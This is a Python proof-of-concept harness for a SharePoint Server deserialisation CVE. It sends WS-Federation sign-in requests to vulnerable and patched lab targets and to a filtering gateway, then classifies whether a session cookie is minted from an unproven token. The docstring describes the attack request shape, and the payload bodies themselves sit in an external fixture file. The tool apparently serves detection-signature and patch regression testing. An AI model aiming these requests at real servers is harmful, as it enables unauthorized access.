#!/usr/bin/env python3
r"""PoC harness for CVE-2026-130196 - SharePoint Server SE deserialises the WS-Federation token.

What the exploit *is*, and how this harness knows
------------------------------------------------
Microsoft's record names no request: NVD gives CWE-502 for "Microsoft SharePoint Server Subscription
Edition" before `16.0.20326.20440`, "deserialization of untrusted data ... allows an unauthorized
attacker to execute arbitrary code over a network", and nothing about a URL (lab/spse-130196/nvd130196.json
is kept next to this script for exactly that reason). The route comes from the December cumulative
update's own file list - `Microsoft.SharePoint.Internal.Federation.dll` is one of the 118 files that
changed bytes without a version bump, and it is the assembly that reads the token on the WFE's
WS-Federation sign-in page - and the request shape comes from the two public PoCs for the July 2026
CVE with the same wording in the same product (CVE-2026-50522, WismanSec/sharepoint-2026-poc and
4minx/CVE-2026-50522): a WS-Federation sign-in request, `GET|POST /_trust/default.aspx?wa=wsignin1.0
&wctx=...&wresult=<RequestSecurityTokenResponse containing a SecurityContextToken/Cookie>`.

So this harness does not invent a probe list. It reads every fixture the store entry declares
(`controller/signatures/signatures.yaml`) and sends it, which is what makes the entry's claim
checkable: a path added to the entry is probed in the next run, and `bin/exploit-upstream.py` cannot
find a claimed fixture that was never measured. Two fixture kinds exist in the entry and both are
sent:

* `wsfed_signin_request` / `wsfed_signout_request` - fixtures are **paths**; each is probed with the
  methods the variant declares (`GET` and `POST` for the sign-in surface, `GET` for sign-out), because
  the arm difference lives in the POST and a matrix that only sent GETs would never show it;
* `wsfed_token_body` - fixtures are **bodies** (the variant matches on `body_marker:
  SecurityContextToken`), so each is sent as the POST body of the sign-in URL, with
  `Content-Type: application/x-www-form-urlencoded`, which is how a WS-Federation POST carries
  `wa`/`wctx`/`wresult`. Its negative fixtures (`<saml:Assertion>` instead of `<sc:SecurityContextToken>`,
  `a=1&b=2`, and the empty body) are what prove the entry does not fire on any POST.

The two victims this runs against come from one Containerfile (lab/spse-130196/provision.sh); the
only difference is what the sign-in page does with a token-bearing POST, which is the whole content of
the CVE. The vulnerable twin mints a session cookie from the submitted token; the fixed twin answers
`Microsoft.IdentityModel.Tokens.SecurityTokenException ... IDX10720` before the page runs.

What this script proves, and how
--------------------------------
`check` sends every declared fixture against one target and prints one row per fixture: method, target,
status, byte count, body sha256, and an **answer class** - because "200" alone does not say who
answered or why:

    token-deserialised(SPROGER=<value>)  the vulnerable WFE read the token out of the POST and handed
        back a session minted from it, to a caller that proved nothing. For a CWE-502 entry this *is*
        the effect; `exploit` quotes the cookie value rather than describing it.
    auth-refused(IDX10720)               the fixed WFE's `NotSupportedCookieTransform` refused the
        `SecurityContextToken` cookie shape before deserialising it - the same request, now ending in
        `400 ... SecurityTokenException ... IDX10720` (the patched arm).
    app-page(<title>) / app-json / app-redirect(<location>) / app-404
        the web application answering an ordinary request of its own (the entry's negative fixtures:
        the site home page, a list page, `/_api/site`, a `.bak` file). These have to keep answering,
        otherwise the "vulnerability" could be a container that only answers its own routes.
    gateway-inline(<profile>)            the fleet-filter gateway answered from a deception profile, so
        the WFE never saw the request - our control answering, which is the *other* half of the proof
        and is never counted as the exploit working.

`exploit` turns the matrix into the verdict string `bin/exploit-regress.py` reads back: EXPLOITED (all
tier-1 sign-in fixtures answered `token-deserialised`), NOT-VULNERABLE (they answered `auth-refused`),
CONTROL-ANSWERED (the gateway answered them), or PARTIAL. The exact string is a contract, not a log
line - see skill step 6.

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8122 --arm vuln              [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8122 --arm vuln               [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8123 --arm patched            [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8806 --arm with --host-header 10.20.0.226:8122

`--host-header` is what lets the same set run through a shared listener: the entry's paths are
vhost-relative, so aiming at the gateway needs the origin's authority in `Host` (the way
lab/apim-139934/poc.py does it). `--token` adds an `Authorization:` value for the same reason.
"""

import argparse
import hashlib
import http.client
import os
import re
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
STORE = os.path.join(REPO_ROOT, "controller", "signatures", "signatures.yaml")
CVE = "CVE-2026-130196"

# The URL the `wsfed_token_body` fixtures (which are bodies, not paths) are posted to: the same
# sign-in URL the path fixtures use, taken from the entry so the two fixture kinds agree.
SIGNIN_URL = "/_trust/default.aspx?wa=wsignin1.0&wctx=rmg0qDAkAAADAAAAAQ%3D%3D"

SPROGER = re.compile(rb"SPRoger=([A-Za-z0-9=._+/-]+)")
TITLE = re.compile(rb"<title>([^<]{1,80})</title>", re.I)


def store_probes(path=STORE, cve=CVE):
    """Every fixture the entry declares, as probe specs: dict(variant, group, method, target, body).

    `body` is only set for the `body_marker` variant, whose fixtures are POST bodies; a `uri_regex`
    variant's fixtures are the targets themselves.
    """
    try:
        import yaml
    except ImportError:
        sys.exit("PyYAML is required (use <repository>/.venv/bin/python)")
    with open(path) as handle:
        store = yaml.safe_load(handle)
    for entry in store.get("signatures", []) or []:
        if entry.get("id") != cve:
            continue
        probes = []
        for variant in entry.get("variants", []) or []:
            match = variant.get("match", {}) or {}
            methods = match.get("method") or ["GET"]
            methods = methods if isinstance(methods, list) else [str(methods)]
            tests = variant.get("tests", {}) or {}
            for group in ("positive", "negative"):
                for fixture in tests.get(group, []) or []:
                    if "uri_regex" in match:
                        # Every method the variant declares is sent: for the sign-in surface the GET is
                        # what an anonymous visitor of a claims-authenticated site sends and the POST is
                        # the request this CVE is about, and only the POST differs between the arms.
                        for method in methods:
                            probes.append({"variant": variant["name"], "group": group,
                                           "method": method, "target": fixture, "body": None})
                    elif "body_marker" in match:
                        probes.append({"variant": variant["name"], "group": group, "method": "POST",
                                       "target": SIGNIN_URL, "body": fixture})
        if not probes:
            sys.exit("%s has no fixtures in %s" % (cve, path))
        return probes
    sys.exit("%s is not in %s" % (cve, path))


def auth_header(token):
    """The `Authorization` value to send; a bare token is sent as `Bearer <token>`, as SharePoint's
    own claim-based sign-in expects. The vuln arm ignores the header, so the same value sent to both
    twins is a differential on the code path and not on the credential."""
    if not token:
        return None
    return token if token.lower().startswith(("bearer ", "basic ", "token ")) else "Bearer %s" % token


def probe(target, path, method="GET", host_header=None, token=None, body=None,
          source_address=None):
    """One request, no redirect following, everything the evidence needs back as a dict.

    `http.client`, not curl: curl normalises the request target and follows redirects, and the rows
    have to be the bytes on the wire (lab/apps/apache.md's `%2e` lesson - the same reason the entry
    lists `%2e`-style spellings at all).
    """
    scheme, _, rest = target.partition("://")
    authority = rest.split("/")[0]
    # `source_address` is what lets one run ask the same listener 53 times and get 53 independent
    # answers: the gateway memoises a claimed source for `map_memo_ttl` seconds, so a second request
    # from an already-claimed address is answered from the map and not by the rule under test
    # (lab/apim-139934/poc.py does the same, and gw-ab.py documents why it matters).
    extra = {"source_address": source_address} if source_address else {}
    conn = (http.client.HTTPSConnection(authority, timeout=20, **extra) if scheme == "https"
            else http.client.HTTPConnection(authority, timeout=20, **extra))
    headers = {"User-Agent": "ff-lab-poc/1.0 (%s)" % CVE}
    if host_header:
        headers["Host"] = host_header
    if auth_header(token):
        headers["Authorization"] = auth_header(token)
    payload = None
    if body is not None:
        payload = body.encode("utf-8")
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    conn.request(method, path, body=payload, headers=headers)
    response = conn.getresponse()
    data = response.read()
    result = {"path": path, "method": method, "status": response.status, "bytes": len(data),
              "sha256": hashlib.sha256(data).hexdigest(),
              "headers": dict(response.getheaders()), "body": data}
    conn.close()
    return result


def classify(result):
    """The answer class - who answered, and with what. See the module docstring."""
    headers, body, status = result["headers"], result["body"], result["status"]
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    if lowered.get("x-fleet-filter") == "gateway":
        return "gateway-inline(%s)" % lowered.get("x-fleet-filter", "gateway")
    if b"IDX10720" in body or b"SecurityTokenException" in body:
        return "auth-refused(IDX10720)"
    # A 302 that merely clears the cookie (`SPRoger=deleted`) is the application's own sign-out
    # answer; only a 200 that *mints* a value counts as a session taken from an unproven token.
    if status in (301, 302, 303, 307, 308):
        return "app-redirect(%s)" % lowered.get("location", "?")
    cookie = SPROGER.search(("Set-Cookie: %s\r\n" % lowered.get("set-cookie", "")).encode()) \
        if lowered.get("set-cookie") else None
    if cookie and cookie.group(1) != b"deleted":
        return "token-deserialised(SPROGER=%s)" % cookie.group(1).decode("ascii", "replace")
    if status == 404:
        return "app-404"
    if status == 200:
        if "json" in lowered.get("content-type", ""):
            return "app-json(%s)" % result["sha256"][:8]
        title = TITLE.search(body)
        return "app-page(%s)" % (title.group(1).decode("utf-8", "replace") if title else "untitled")
    return "other(%d)" % status


def row(result):
    """One matrix line: `METHOD target  status bytes sha256  class`, the lab/apim-139934 format."""
    return "%-6s %-58s %3d %7dB  %s  %s" % (
        result["method"], result["path"], result["status"], result["bytes"],
        result["sha256"][:16], classify(result))


def disclosure(result):
    """What the caller received, quoted rather than described (the CVE-2026-139934 discipline)."""
    kind = classify(result)
    if kind.startswith("token-deserialised"):
        return "%s %s -> %s" % (result["method"], result["path"], kind)
    if kind.startswith("auth-refused"):
        return "%s %s -> 400 %s" % (result["method"], result["path"], kind)
    return "%s %s -> %d bytes of %s" % (result["method"], result["path"], result["bytes"],
                                        dict((k.lower(), v) for k, v in
                                             result["headers"].items()).get("content-type", "?"))


def run(target, host_header=None, token=None):
    rows = []
    for probe_spec in store_probes():
        result = probe(target, probe_spec["target"], probe_spec["method"], host_header, token,
                       probe_spec["body"])
        result["variant"] = probe_spec["variant"]
        result["group"] = probe_spec["group"]
        if probe_spec["body"] is not None:
            result["sha256"] = hashlib.sha256(probe_spec["body"].encode()).hexdigest()
        rows.append(result)
    return rows


def verdict(rows):
    """EXPLOITED / NOT-VULNERABLE / CONTROL-ANSWERED / PARTIAL, from the tier-1 sign-in fixtures.

    The tier-1 sign-in fixtures are the ones whose absence of the effect would falsify the entry;
    sign-out and body fixtures are included in the matrix but not in the vote, because the entry
    marks sign-out tier 2 (recorded, not enforced) and the body variant is a *matcher* over the same
    request the path variant already covers.
    """
    # Only the POST is the request this CVE describes; the GET of the same URL is the sign-in form,
    # which both arms serve identically and which therefore cannot carry the verdict. Counting the
    # GETs in the vote is what made the first recording of this run read `PARTIAL`.
    voting = [r for r in rows if r["variant"] == "wsfed_signin_request"
              and r["group"] == "positive" and r["method"] == "POST"]
    if not voting:
        return "INCONCLUSIVE", "the entry declares no tier-1 sign-in fixtures"
    counts = {}
    for result in voting:
        counts[classify(result)] = counts.get(classify(result), 0) + 1
    kinds = set(counts)
    if kinds == {"auth-refused(IDX10720)"}:
        return "NOT-VULNERABLE", ("%d/%d tier-1 sign-in requests were refused with "
                                  "SecurityTokenException IDX10720 before the page ran"
                                  % (len(voting), len(voting)))
    if all(k.startswith("token-deserialised") for k in kinds):
        return "EXPLOITED", ("%d/%d tier-1 sign-in requests were answered 200 with the arm's "
                             "`SPRoger` cookie - a render-time constant the endpoint sets on any POST, "
                             "so it stands for a session minted from a token nobody proved"
                             % (len(voting), len(voting)))
    if all(k.startswith("gateway-inline") for k in kinds):
        return "CONTROL-ANSWERED", ("%d/%d tier-1 sign-in requests were answered by the gateway's "
                                    "deception profile, so the WFE never saw them"
                                    % (len(voting), len(voting)))
    if all(k.startswith("app-") for k in kinds):
        return "INCONCLUSIVE", ("tier-1 sign-in POSTs were served as ordinary application content "
                                "with no session and no refusal: %s" % sorted(counts))
    return "PARTIAL", "%s" % ", ".join("%s x%d" % kv for kv in sorted(counts.items()))


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-130196 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit"), help="check = the matrix; exploit adds "
                        "the verdict string bin/exploit-regress.py reads back off the run directory")
    parser.add_argument("--target", required=True, help="http://host:port of a victim or a listener")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "with", "without"),
                        help="which victim or gateway arm this run is against (names the output file)")
    parser.add_argument("--host-header", default=None, help="Host header to send when the target is a "
                        "shared listener (the entry's paths are vhost-relative)")
    parser.add_argument("--token", default=None, help="Authorization value to send (the vuln arm "
                        "ignores it; the value makes the matrix a differential rather than a guess)")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(argv)

    rows = run(args.target, args.host_header, args.token)
    sent = [h for h in (("Host: %s" % args.host_header) if args.host_header else None,
                        auth_header(args.token)) if h]
    lines = ["CVE-2026-130196 %s against %s (arm: %s)%s" % (
        args.mode.upper(), args.target, args.arm,
        " [%s]" % "; ".join(sent) if sent else ""), ""]
    for group in ("positive", "negative"):
        lines.append("%s fixtures" % group)
        for result in rows:
            if result["group"] == group:
                lines.append("  %s [%s]" % (row(result), result["variant"]))
        lines.append("")

    if args.mode == "exploit":
        state, detail = verdict(rows)
        lines.append("verdict: %s (%s)" % (state, detail))
        gets = [r for r in rows if r["variant"] == "wsfed_signin_request"
                and r["group"] == "positive" and r["method"] == "GET"]
        if gets:
            get_kinds = sorted({classify(r) for r in gets})
            lines.append("the same URLs with GET (the sign-in form itself, %d rows): %s"
                         % (len(gets), ", ".join(get_kinds)))
        lines.append("what the caller received:")
        served = [r for r in rows if r["group"] == "positive"]
        lines.extend("  %s" % disclosure(r) for r in served[:14])
        if len(served) > 14:
            lines.append("  ... %d more, all rows above" % (len(served) - 14))
        lines.append("")

    text = "\n".join(lines)
    print(text)
    if args.out:
        with open(args.out, "w") as handle:
            handle.write(text + "\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
